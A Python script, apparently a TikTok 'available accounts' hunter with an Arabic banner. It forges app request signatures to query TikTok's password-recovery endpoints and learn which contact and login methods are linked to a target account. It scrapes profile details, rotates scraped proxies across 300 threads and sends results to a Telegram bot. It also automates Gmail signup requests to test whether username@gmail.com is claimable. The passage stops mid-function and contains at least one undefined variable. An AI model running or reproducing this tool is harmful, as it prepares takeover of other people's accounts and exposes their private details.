
import requests
import time
import urllib.parse
import json, sys
from hsopyt import Gorgon, Ladon, Argus, md5
import SignerPy
import binascii
import secrets
import threading
import random, re
import uuid, os
from concurrent.futures import ThreadPoolExecutor
from ms4 import InfoTik

good, bad, good1, bad1 = 0, 0, 0, 0
P = '\x1b[1;97m'
B = '\x1b[1;94m'
O = '\x1b[1;96m'
Z = '\x1b[1;31m'
X = '\x1b[1;33m'
F = '\x1b[2;32m'
F1 = '\x1b[38;5;76m'
C1 = '\x1b[38;5;120m'
L = '\x1b[1;95m'
C = '\x1b[2;35m'
A = '\x1b[2;39m'
J = '\x1b[38;5;208m'
J1 = '\x1b[38;5;202m'
J22 = '\x1b[38;5;209m'
RED = '\x1b[1;31m'
ORANGE = '\x1b[38;5;208m'
W = '\x1b[0m'
a2 = '\x1b[1;34m'
a3 = '\x1b[1;32m'
a4 = '\x1b[1;33m'
a5 = '\x1b[1;36m'
P1 = '\x1b[38;5;150m'
P2 = '\x1b[38;5;190m'

def xor(string):
  return "".join([hex(ord(c) ^ 5)[2:] for c in string])

def sign(params, payload=None, sec_device_id='', cookie=None, aid=1340, license_id=1611921764, sdk_version_str='v05.00.06-ov-android', sdk_version=167775296, platform=0, unix=None):
    x_ss_stub = md5(payload.encode('utf-8')).hexdigest() if payload else md5("".encode('utf-8')).hexdigest()
    if not unix:
        unix = time.time()
    gorgon_data = Gorgon(params, unix, payload, cookie).get_value()
    return {
        'x-gorgon': gorgon_data['x-gorgon'],
        'x-khronos': gorgon_data['x-khronos'],
        'content-length': str(len(payload)) if payload else "0",
        'x-ss-stub': x_ss_stub.upper(),
        'x-ladon': Ladon.encrypt(int(unix), license_id, aid),
        'x-argus': Argus.get_sign(params, x_ss_stub, int(unix), platform=platform, aid=aid, license_id=license_id, sec_device_id=sec_device_id, sdk_version=sdk_version_str, sdk_version_int=sdk_version)
    }

def sign2(params, payload: str = None, sec_device_id: str = "", cookie: str or None = None, aid: int = 1233, license_id: int = 1611921764, sdk_version_str: str = "2.3.1.i18n", sdk_version: int = 2, platform: int = 19, unix: int = None):
    x_ss_stub = md5(payload.encode('utf-8')).hexdigest() if payload != None else None
    data = payload
    if not unix: unix = int(time.time())
    return Gorgon(params, unix, payload, cookie).get_value() | { 
        "x-ladon": Ladon.encrypt(unix, license_id, aid),
        "x-argus": Argus.get_sign(params, x_ss_stub, unix, platform=platform, aid=aid, license_id=license_id, sec_device_id=sec_version_str if isinstance(sdk_version_str, str) else sdk_version_str, sdk_version_int=sdk_version)
    }

Hostnames = ["api16-normal-c-alisg.tiktokv.com", "api.tiktokv.com", "api-h2.tiktokv.com", "api-va.tiktokv.com", "api16.tiktokv.com", "api16-va.tiktokv.com", "api19.tiktokv.com", "api19-va.tiktokv.com", "api21.tiktokv.com", "api15-h2.tiktokv.com", "api21-h2.tiktokv.com", "api21-va.tiktokv.com", "api22.tiktokv.com", "api22-va.tiktokv.com", "api-t.tiktok.com", "api16-normal-baseline.tiktokv.com", "api23-normal-zr.tiktokv.com", "api21-normal.tiktokv.com", "api22-normal-zr.tiktokv.com", "api33-normal.tiktokv.com", "api22-normal.tiktokv.com", "api31-normal.tiktokv.com", "api15-normal.tiktokv.com", "api31-normal-cost-sg.tiktokv.com", "api3-normal.tiktokv.com", "api31-normal-zr.tiktokv.com", "api9-normal.tiktokv.com", "api16-normal.tiktokv.com", "api16-normal.ttapis.com", "api19-normal-zr.tiktokv.com", "api16-normal-zr.tiktokv.com", "api16-normal-apix.tiktokv.com", "api74-normal.tiktokv.com", "api32-normal-zr.tiktokv.com", "api23-normal.tiktokv.com", "api32-normal.tiktokv.com", "api16-normal-quic.tiktokv.com", "api-normal.tiktokv.com", "api16-normal-apix-quic.tiktokv.com", "api19-normal.tiktokv.com", "api31-normal-cost-mys.tiktokv.com", "im-va.tiktokv.com", "imapi-16.tiktokv.com", "imapi-16.musical.ly", "imapi-mu.isnssdk.com", "api.tiktok.com", "api.ttapis.com", "api.tiktokv.us", "api.tiktokv.eu", "api.tiktokw.us", "api.tiktokw.eu", "webcast-ws16-normal-useast5.tiktokv.us", "webcast-ws16-normal-useast8.tiktokv.us", "webcast16-normal-useast5.tiktokv.us", "webcast16-normal-useast8.tiktokv.us", "webcast19-normal-useast5.tiktokv.us", "webcast19-normal-useast8.tiktokv.us", "api.tiktokv.us", "api16-core-useast5.tiktokv.us", "api16-core-useast8.tiktokv.us", "api16-normal-useast5.tiktokv.us", "api16-normal-useast8.tiktokv.us", "api19-core-useast5.tiktokv.us", "api19-core-useast8.tiktokv.us", "api19-normal-useast5.tiktokv.us", "api19-normal-useast8.tiktokv.us", "ad.tiktokv.us", "tiktokv.us", "tiktokw.us"]

def get_available_ways(host, token, params, cookies, proxies=None):
    try:
        params_step2 = params.copy()
        params_step2['not_login_ticket'] = token
        params_step2['ts'] = str(int(time.time()))
        params_step2['_rticket'] = str(int(time.time() * 1000))

        url_step2 = f"https://{host}/passport/auth/available_ways/?" + urllib.parse.urlencode(params_step2)

        signature_step2 = SignerPy.sign(params=url_step2, payload=None, version=4404)
        
        headers_step2 = {
            'User-Agent': "com.zhiliaoapp.musically.go/410203 (Linux; U; Android 14; ar; RMX3834; Build/UP1A.231005.007;tt-ok/3.12.13.44.lite-ul)",
            'x-ss-req-ticket': signature_step2['x-ss-req-ticket'],
            'x-ss-stub': signature_step2['x-ss-stub'],
            'x-gorgon': signature_step2["x-gorgon"],
            'x-khronos': signature_step2["x-khronos"],
            'x-tt-passport-csrf-token': cookies['passport_csrf_token'],
            'passport_csrf_token': cookies['passport_csrf_token'],
            'content-type': "application/x-www-form-urlencoded",
            'x-ss-dp': "1340",
            'sdk-version': "2",
            'x-tt-ultra-lite': "1",
        }

        res_step2 = requests.post(
            url_step2,
            headers=headers_step2,
            cookies=cookies,
            timeout=15,
        )
        
        response_json_step2 = res_step2.json()
  
        if 'success' in response_json_step2.get("message", ""):
            data_step2 = response_json_step2.get('data', {})
            
            return {
                'data': {
                    'has_email': data_step2.get('has_email', False),
                    'has_mobile': data_step2.get('has_mobile', False),
                    'has_oauth': data_step2.get('has_oauth', False),
                    'has_passkey': data_step2.get('has_passkey', False),
                    'oauth_platforms': data_step2.get('oauth_platforms', [])
                },
                'message': 'success',
                'host': host
            }
          
    except:
        pass
    return None

def find_account_end_point(username, proxies=None):
    for host in Hostnames:
        try:
            secret = secrets.token_hex(16)
            cookies = {
                "passport_csrf_token": secret,
                "passport_csrf_token_default": secret
            }

            params = {
                'request_tag_from': "h5",
                'manifest_version_code': "410203",
                '_rticket': str(int(time.time() * 1000)),
                'app_language': "ar",
                'app_type': "normal",
                'iid': str(random.randint(1, 10**19)),
                'app_package': "com.zhiliaoapp.musically.go",
                'channel': "googleplay",
                'device_type': "RMX3834",
                'language': "ar",
                'host_abi': "arm64-v8a",
                'locale': "ar",
                'resolution': "720*1454",
                'openudid': "b57299cf6a5bb211",
                'update_version_code': "410203",
                'ac2': "lte",
                'cdid': str(uuid.uuid4()),
                'sys_region': "EG",
                'os_api': "34",
                'timezone_name': "Asia/Baghdad",
                'dpi': "272",
                'carrier_region': "IQ",
                'ac': "4g",
                'device_id': str(random.randint(1, 10**19)),
                'os': "android",
                'os_version': "14",
                'timezone_offset': "10800",
                'version_code': "410203",
                'app_name': "musically_go",
                'ab_version': "41.2.3",
                'version_name': "41.2.3",
                'device_brand': "realme",
                'op_region': "IQ",
                'ssmix': "a",
                'device_platform': "android",
                'build_number': "41.2.3",
                'region': "EG",
                'aid': "1340",
                'ts': str(int(time.time())),
                'okhttp_version': "4.1.103.107-ul",
                'use_store_region_cookie': "1"
            }

            url = f"https://{host}/passport/find_account/tiktok_username/?" + urllib.parse.urlencode(params)

            payload = {
                'mix_mode': "1",
                'username': username,
            }

            signature = SignerPy.sign(params=url, payload=payload, version=4404)

            headers = {
                'User-Agent': "com.zhiliaoapp.musically.go/410203 (Linux; U; Android 14; ar; RMX3834; Build/UP1A.231005.007;tt-ok/3.12.13.44.lite-ul)",
                'x-ss-req-ticket': signature['x-ss-req-ticket'],
                'x-ss-stub': signature['x-ss-stub'],
                'x-gorgon': signature["x-gorgon"],
                'x-khronos': signature["x-khronos"],
                'x-tt-passport-csrf-token': cookies['passport_csrf_token'],
                'passport_csrf_token': cookies['passport_csrf_token'],
                'content-type': "application/x-www-form-urlencoded",
                'x-ss-dp': "1340",
                'sdk-version': "2",
                'x-tt-ultra-lite': "1",
                'x-vc-bdturing-sdk-version': "2.3.15.i18n",
                'ttzip-tlb': "1",
            }

            response = requests.post(
                url,
                data=payload,
                headers=headers,
                cookies=cookies,
                timeout=15
            )
            try:
                data = response.json()
                if data.get('message') == 'success':
                    token = data["data"]["token"]
                    return get_available_ways(host, token, params, cookies, proxies)
            except:
                pass
        except:
            pass
    return None

def info(username):
    headers = {
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Android 10; Pixel 3 Build/QKQ1.200308.002; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/125.0.6394.70 Mobile Safari/537.36 trill_350402 JsSdk/1.0 NetType/MOBILE Channel/googleplay AppName/trill app_version/35.3.1 ByteLocale/en ByteFullLocale/en Region/IN AppId/1180 Spark/1.5.9.1 AppVersion/35.3.1 BytedanceWebview/d8a21c6",
    }
    try:
        tikinfo = requests.get(f'https://www.tiktok.com/@{username}', headers=headers, timeout=10).text
        info_data = str(tikinfo.split('webapp.user-detail"')[1]).split('"RecommendUserList"')[0]
        id = str(info_data.split('id":"')[1]).split('",')[0]
        return id
    except:
        return None

def get_level(username):
    try:
        user_id = info(username)
        if not user_id:
            return "N/A"
        
        url = "https://webcast16-normal-no1a.tiktokv.eu/webcast/user/?request_from=profile_card_v2&request_from_scene=1&target_uid=" + str(user_id) + "&iid=" + str(random.randint(1, 10**19)) + "&device_id=" + str(random.randint(1, 10**19)) + "&ac=wifi&channel=googleplay&aid=1233&app_name=musical_ly&version_code=300102&version_name=30.1.2&device_platform=android&os=android&ab_version=30.1.2&ssmix=a&device_type=RMX3511&device_brand=realme&language=ar&os_api=33&os_version=13&openudid=" + str(binascii.hexlify(os.urandom(8)).decode()) + "&manifest_version_code=2023001020&resolution=1080*2236&dpi=360&update_version_code=2023001020&_rticket=" + str(round(random.uniform(1.2, 1.6) * 100000000) * -1) + "4632" + "&current_region=IQ&app_type=normal&sys_region=IQ&mcc_mnc=41805&timezone_name=Asia%2FBaghdad&carrier_region_v2=418&residence=IQ&app_language=ar&carrier_region=IQ&ac2=wifi&uoo=0&op_region=IQ&timezone_offset=10800&build_number=30.1.2&host_abi=arm64-v8a&locale=ar&region=IQ&content_language=gu%2C&ts=" + str(round(random.uniform(1.2, 1.6) * 100000000) * -1) + "&cdid=" + str(uuid.uuid4()) + "&webcast_sdk_version=2920&webcast_language=ar&webcast_locale=ar_IQ"
        
        headers = {'User-Agent': "com.zhiliaoapp.musically/2023001020 (Linux; U; Android 13; ar; RMX3511; Build/TP1A.220624.014; Cronet/TTNetVersion:06d6a583 2023-04-17 QuicVersion:d298137e 2023-02-13)"}
        headers.update(sign2(url.split('?')[1], '', "AadCFwpTyztA5j9L" + ''.join(secrets.choice('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789') for _ in range(9)), None, 1233))
        response = requests.get(url, headers=headers, timeout=10)
        level_match = re.search(r'"default_pattern":"(.*?)"', response.text)
        if level_match:
            level_text = level_match.group(1)
            number_match = re.search(r'\d+', level_text)
            if number_match:
                return number_match.group(0)
            return level_text
        return "N/A"
    except:
        return "N/A"

def get_tiktok_info(username):
    try:
        result = find_account_end_point(username)
        user_id = info(username)
        level = get_level(username)
        
        if result:
            data = result['data']
            
            info_dict = {
                'username': username,
                'email': data.get('has_email', False),
                'mobile': data.get('has_mobile', False),
                'oauth': data.get('has_oauth', False),
                'passkey': data.get('has_passkey', False),
                'oauth_platforms': data.get('oauth_platforms', []),
                'uid': user_id if user_id else 'N/A',
                'level': level if level else 'N/A'
            }
            
            return info_dict
        else:
            return {
                'username': username,
                'email': False,
                'mobile': False,
                'oauth': False,
                'passkey': False,
                'oauth_platforms': [],
                'uid': 'N/A',
                'level': 'N/A'
            }
    except:
        return {
            'username': username,
            'email': False,
            'mobile': False,
            'oauth': False,
            'passkey': False,
            'oauth_platforms': [],
            'uid': 'N/A',
            'level': 'N/A'
        }

def send_to_bot(username):
    try:
        info = get_tiktok_info(username)
        
        if info['uid'] == 'N/A':
            message = f"""¸¸.•´¯`•.¸ Ā₣ŔΐŦ ¸.•´¯`•.¸¸
 Username: {info['username']}
 email: {username}@gmail.com
 Email: {info['email']}
 Mobile: {info['mobile']}
 Oauth: {info['oauth_platforms']}
 Uid: {info['uid']}
 Level: {info['level']}
¸¸.•´¯`•.¸ ŦΐЌŦǾЌ ¸.•´¯`•.¸¸"""
        else:
            try:
                headers = {
                    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Android 10; Pixel 3 Build/QKQ1.200308.002; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/125.0.6394.70 Mobile Safari/537.36 trill_350402 JsSdk/1.0 NetType/MOBILE Channel/googleplay AppName/trill app_version/35.3.1 ByteLocale/en ByteFullLocale/en Region/IN AppId/1180 Spark/1.5.9.1 AppVersion/35.3.1 BytedanceWebview/d8a21c6",
                }
                tikinfo = requests.get(f'https://www.tiktok.com/@{username}', headers=headers, timeout=10).text
                
                nickname = re.search(r'"uniqueId":"[^"]+","nickname":"([^"]+)"', tikinfo)
                nickname = nickname.group(1) if nickname else 'N/A'
                
                followers = re.search(r'"followerCount":(\d+)', tikinfo)
                followers = followers.group(1) if followers else 'N/A'
                
                following = re.search(r'"followingCount":(\d+)', tikinfo)
                following = following.group(1) if following else 'N/A'
                
                video = re.search(r'"videoCount":(\d+)', tikinfo)
                video = video.group(1) if video else 'N/A'
                
                likes = re.search(r'"heartCount":(\d+)', tikinfo)
                likes = likes.group(1) if likes else 'N/A'
                
                private = re.search(r'"privateAccount":(true|false)', tikinfo)
                private = private.group(1) if private else 'false'
                
                bio = re.search(r'"signature":"([^"]+)"', tikinfo)
                bio = bio.group(1) if bio else 'N/A'
                
                country = re.search(r'"region":"([^"]+)"', tikinfo)
                country = country.group(1) if country else 'N/A'
                
                verified = re.search(r'"verified":(true|false)', tikinfo)
                verified = verified.group(1) if verified else 'false'
                
                create_time = re.search(r'"createTime":(\d+)', tikinfo)
                if create_time:
                    create_time = time.strftime('%Y', time.localtime(int(create_time.group(1))))
                else:
                    create_time = 'N/A'
                
                message = f"""¸¸.•´¯`•.¸ ŦΐЌŦǾЌ ¸.•´¯`•.¸¸
 Level : {info['level']}
 Email: {info['email']}
 Mobile: {info['mobile']}
 Hidden : {info['passkey']}
 Oauth: {info['oauth_platforms']}
 UserName: {username}
 email: {username}@gmail.com
 Nickname: {nickname}
 Uid: {info['uid']}
 Followers: {followers}
 Following: {following}
 Video {video}
 Like: {likes}
 verified: {verified}
 Private: {private}
 Country: {country}
 Data: {create_time}
 Bio: {bio}
 TLE :  @AFR_0 - @LPB_B
¸¸.•´¯`•.¸ ŦΐЌŦǾЌ ¸.•´¯`•.¸¸"""
            except:
                message = f"""¸¸.•´¯`•.¸ ŦΐЌŦǾЌ ¸.•´¯`•.¸¸
 LIVIL: {info['level']}
 Email: {info['email']}
 Mobile: {info['mobile']}
ة Hidden : {info['passkey']}
 Oauth: {info['oauth_platforms']}
 verified: false
 Username: {username}
 email: {username}@gmail.com
 Nickname: N/A
 Uid: {info['uid']}
 Followers: N/A
 Following: N/A
 VIDEO: N/A
 LIKE: N/A
 Private: false
 Country: N/A
 Data: N/A
 Bio: N/A
 TLE :  @AFR_0 - @LPB_B
¸¸.•´¯`•.¸ ŦΐЌŦǾЌ ¸.•´¯`•.¸¸"""
        
        url = f"https://api.telegram.org/bot{tok}/sendMessage"
        data = {
            'chat_id': iid,
            'text': message,
            'parse_mode': 'HTML'
        }
        requests.post(url, data=data, timeout=10)
        return True
    except:
        return False

h = f"""{F} ▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬{J22}Ā₣ŔΐŦ{F}▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬

       {F}█████╗  ███████╗ ██████╗  ██╗ ████████╗
      ██╔══██╗ ██╔════╝ ██╔══██╗ ██║ ╚══██╔══╝
      ███████║ █████╗   ██████╔╝ ██║    ██║
      ██╔══██║ ██╔══╝   ██╔══██╗ ██║    ██║
      ██║  ██║ ██║      ██║  ██║ ██║    ██║
      ╚═╝  ╚═╝ ╚═╝      ╚═╝  ╚═╝ ╚═╝    ╚═╝
        {F}¸.•´¯`•.¸¸  {P2}متاحات تيكتوك {F}¸.•´¯`•.¸¸
              {J22}TLE : @AFR_0 / @LPB_B

 {F}▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬{J22}Ā₣ŔΐŦ{F}▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬
"""

print(h)
tok = input(f'{F}Enter TOKEN: {Z}')
iid = input(f'{F}Enter Id: {Z}')
os.system('clear')
print(h)
print(f'     {J}[{F1}1{J}] {F}Get{J1}-{F}Proxy')
print(f'     {J}[{F1}2{J}] {F}Checker{J1}-{F}Random')
tt = input(f'     {Z}[{F}×{Z}]{X} Choose {J}: {P}')
os.system('clear')
print(h)
if tt == "1":
     e = 0
     er = 0
     PR1 = 'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt'
     PR2 = "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt"
     PR3 = "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt"
     ls = []
     try:
          os.remove('SAIPR_REPORT_Prox_SAIPR.txt')
     except:
          pass
     try:
          os.remove('PROXY_TIK.txt')
     except:
          pass
     DA3 = requests.get("%s" % (PR1)).text
     with open('PROXY_TIK.txt', 'a') as Prox1y:
          Prox1y.write(DA3 + "\n")
     DA1 = requests.get("%s" % (PR2)).text
     with open('PROXY_TIK.txt', 'a') as Prox1y:
          Prox1y.write(DA1 + "\n")
     DA2 = requests.get("%s" % (PR3)).text
     with open('PROXY_TIK.txt', 'a') as Prox1y:
          Prox1y.write(DA2 + "\n")
     try:
          O = open('PROXY_TIK.txt', 'r').read().splitlines()
          for prox in O:
               ls.append(prox)
     except:
          print("STOP")
          exit()
     def af():
          global e, er
          while 1:
               proxies1 = str(random.choice(ls))
               try:
                    headers = {"user-agent": 'com.zhiliaoapp.musically/2023100040 (Linux; U; Android 9; en; G011A; Build/PI;tt-ok/3.12.13.1)'}
                    requests.get(f"https://api16-normal-c-useast1a.tiktokv.com/aweme/v2/aweme/feedback/?", headers=headers, proxies={'https': f'socks5://{proxies1}', 'https': f'socks4://{proxies1}', 'https': f'http://{proxies1}'}).text
                    with open('SAIPR_REPORT_Prox_SAIPR.txt', 'a') as Prox1y:
                            Prox1y.write(proxies1 + '\n')
                            
                    e += 1
                    print(f'\r{F}PROXY: {C1}{e} {J22}- {X}False {Z}{er} {J22}- {P}[{C1}{proxies1}]   ', end='')
               except:
                    er += 1
                    print(f'\r{F}PROXY: {C1}{e} {J22}- {X}False {Z}{er} {J22}- {P}[{C1}{proxies1}]   ', end='')
     for i in range(300):
          t = threading.Thread(target=af)
          t.start()
elif tt == "2":
    def gmail(email):
        global good, bad, good1, bad1
        username = email.split('@')[0]  
        name = ''.join(random.choice('abcdefghijklmnopqrstuvwxyz') for i in range(random.randrange(5, 10)))
        birthday = random.randrange(1980, 2010), random.randrange(1, 12), random.randrange(1, 28)
        s = requests.Session()
        headers = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'en-US,en;q=0.9', 'referer': 'https://accounts.google.com/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36', 'x-browser-channel': 'stable', 'x-browser-copyright': 'Copyright 2024 Google LLC. All rights reserved.', 'x-browser-year': '2024'}
        params = {'biz': 'false', 'continue': 'https://mail.google.com/mail/u/0/', 'ddm': '1', 'emr': '1', 'flowEntry': 'SignUp', 'flowName': 'GlifWebSignIn', 'followup': 'https://mail.google.com/mail/u/0/', 'osid': '1', 'service': 'mail'}
        response = s.get('https://accounts.google.com/lifecycle/flows/signup', params=params, headers=headers)
        tl = response.url.split('TL=')[1] 
        s1 = response.text.split('"Qzxixc":"')[1].split('"')[0]
        at = response.text.split('"SNlM0e":"')[1].split('"')[0]
        headers = {'accept': '*/*', 'accept-language': 'en-US,en;q=0.9', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'origin': 'https://accounts.google.com', 'referer': 'https://accounts.google.com/', 'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36', 'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]', 'x-goog-ext-391502476-jspb': f'["{s1}"]', 'x-same-domain': '1'}
        params = {'rpcids': 'E815hb', 'source-path': '/lifecycle/steps/signup/name', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
        data = 'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{}%5C%22%2C%5C%22%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2C%5B%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%2C%5C%22mail%5C%22%5D%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(name, at)
        response = s.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data).text
        headers = {'accept': '*/*', 'accept-language': 'en-US,en;q=0.9', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'origin': 'https://accounts.google.com', 'referer': 'https://accounts.google.com/', 'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36', 'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]', 'x-goog-ext-391502476-jspb': f'["{s1}"]', 'x-same-domain': '1'}
        params = {'rpcids': 'eOY7Bb', 'source-path': '/lifecycle/steps/signup/birthdaygender', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
        data = 'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{}%2C{}%2C{}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22%3Cf7Nqs-sCAAZfiOnPf4iN_32KOpLfQKL0ADQBEArZ1IBDTUyai2FYax3ViMI2wqBpWShhe-OPRhpMjnm9s14Yu65MknXEBWcyTyF3Jx0pzQAAAeGdAAAAC6cBB7EATZAxrowFF7vQ68oKqx7_sdcR_u8t8CJys-8G4opCIVySwUYaUnm-BovA8aThYLISPNMc8Pl3_B0GnkQJ_W4SIed6l6EcM7QLJ8AXVNAaVgbhsnD7q4lyQnlvR14HRW10oP85EU_bwG1E4QJH1V0KnVS4mIeoqB7zHOuxMuGifv6MB3GghUGTewh0tMN1jaf8yvX804tntlrlxm3OZgCZ2UxgDjUVOKFMv1Y3Txr16jJEJ56-T7qrPCtt6H1kmUvCIl_RDZzbt_sj5OLnbX1UvVA-VgG8-X9AJdvGhCKVhkf3iSkjy6_ZKsZSbsOsMjrm7ggnLdMStIf4AzbJIyMC7q4JMCaDaW_UI9SgquR8mHMpHGRmP7zY-WE47l7uRSpkI6oV93XJZ1zskJsxaDz7sDYHpzEL1RGPnkZU45XkIkwuc1ptU_AiM6SQyoZK7wFnhYxYfDQjSwaC7lOfngr6F2e4pDWkiC96QY4xLr6m2oUoDbyKR3ykccKEECEakFKzS-wSxIt9hK6nw-a9PEpVzhf6uIywZofNCs0KJOhhtv_ReG24DOC6NHX-FweCOkiYtT2sISrm6H8Wr4E89oU_mMWtpnXmhs8PB28SXw42-EdhRPsdcQkgKycOVT_IXwCc4Td9-t7715HP-L2XLk5i05aUrk-sHPPEz8SyL3odOb1SkwQ69bRQHfbPZr858iTDD0UaYWE_Jmb4wlGxYOSsvQ3EIljWDtj69cq3slKqMQu0ZC9bdqEh0p_T9zvsVwFiZThf19JL8PtqlXH5bgoEnPqdSfYbnJviQdUTAhuBPE-O8wgmdwl22wqkndacytncjwGR9cuXqAXUk_PbS-0fJGxIwI6-b7bhD7tS2DUAJk708UK5zFDLyqN6hFtj8AAjNM-XGIEqgTavCRhPnVT0u0l7p3iwtwKmRyAn42m3SwWhOQ6LDv-K2DyLl2OKfFu9Y-fPBh-2K2hIn2tKoGMgVbBR8AsVsYL7L6Bh5JIW7LCHaXNk3oDyHDx5QFaPtMmnIxcfFG90YSEPIgWV2nb67zDDacvvCkiPEQMXHJUcz1tuivaAgCTgW68wNYkUt89KJDhJTSWY2jcPsDIyCnS-SGESyR7mvbkvC3Robo0zVQm6q3Z73si9uqJiPmUGgBLycxUq2A_L3B-Hz35vBm5Oc5Hbe8hJToB03ilQzLa8Kld5BY8_kmmh6kfrOvi07uwfusHv3mKfijE2vaK3v2O2He41hCaOv3ExSfdPKb2V5nPPTw8ryyC5ZwlM_DLCU_k5xONsh4uplpRmydmJcit4aj5Ig0qLVF9MxIWU5xoDlvhKL9jHh-HVgIe-CPp4RMM5BfTxDgtESiF97RWjwrNeKn6Fc4311AdCrfZMcZ0F2JnQsfKAz4H-hoWbrOEVBkPcBt5umJ_iaCm0cQ2XTQMjzAtfWbRe6EGSxbkK-DXBl4EQM-6cnH1139MIHLzNou_Tltbl2HaomCS044CwhRNpe95KuYhM4Fz0Z_8rRjqy48tS_L4kQMX1CtxjBNfd4eUoaAIwAcz3LaL5BwL0DAYcV3xruTTuy6X8zFHe8fAIB9pJ_Pw0YJm3Ye28_tTg5xk0R4EU7_IPIHk6RrtSsG0Rfst3Qi5NRfWFg5h9LlmlHO_EUhdw1wbCICTqbS2A94aIBSCQzn7RmqOTTSIXwgFwnSBRKvoo0v9tKQ2rnMZsXRhzQgxwfmYOq29EUbuHmmWQjpRhfzX1Z6-5gXRPr4-PjrInsTiAi36xDyc8a1yTAhKMwnvf3GNqcK8lqx80VCASvcpYxGIAFl4QghroZbIJXlhccCWVF_xrzsw83QUdoZ5ExWi5f_cLvEXeZssdtan1orOaPJuWXT_0ryzpS9fOGtT68pL4HMAPLPpfwhiZ-wtZQU0oVy6T2L6oP1SIHQDU_QDaMR0MkStXNDj69r5cTDdYZiIbFkvWYeL1afTEljx1i2n2KKnDmpJfx2HeGCSZBMKZey24z_LDLA7MyJ2VBo4Zvmm23dwhWHOly56w9ul4sWzpHqgsqmKynRoaq9SXKrrmbR3f2GKBHSvy3Jm0Ln52zwIQfFSXpOjGXq5pkOXlvQc6MPuV3zADVmcUZs6ywI-ER3PkAaA-f-zG-ke_6jvOzGp6WF8UxnIk5tq3tus_R5pUjVQFjk6qZtWOP8VZd1TeJ54Oo_ywj8YAYCphkDtFYRMZSubmnI-F9LLlAfOiDwQ7r-iNvp8psduy9xrWdIpE_l23Y_qYJPHwvtopL3lB7juqEiFkhUts7NEugyWY-m6-9oEgsOY0lM4746V-XUxSeS7UkZkQZZM19g7GkWjJ61D98i0m2u_UYLnyDFQEaIxVhFcmS1Zq7OMsKm_gYpMt4LuD1F3N__Vj05QNyI59QNQADODveiHpfVva9Cd2AzBm9AKGwU4xDS_FyX3XRsRbfQFtqNzPf1LAERHlnHFn%5C%22%2C%5Bnull%2Cnull%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%5C%22mail%5C%22%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(birthday[0], birthday[1], birthday[2], at)
        response = s.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data).text
        headers = {'accept': '*/*', 'accept-language': 'en-US,en;q=0.9', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'origin': 'https://accounts.google.com', 'referer': 'https://accounts.google.com/', 'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36', 'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]', 'x-goog-ext-391502476-jspb': '["' + s1 + '"]', 'x-same-domain': '1'}
        params = {'rpcids': 'NHJMOd', 'source-path': '/lifecycle/steps/signup/username', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
        data = 'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{}%5C%22%2C0%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C152855%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(username, at)
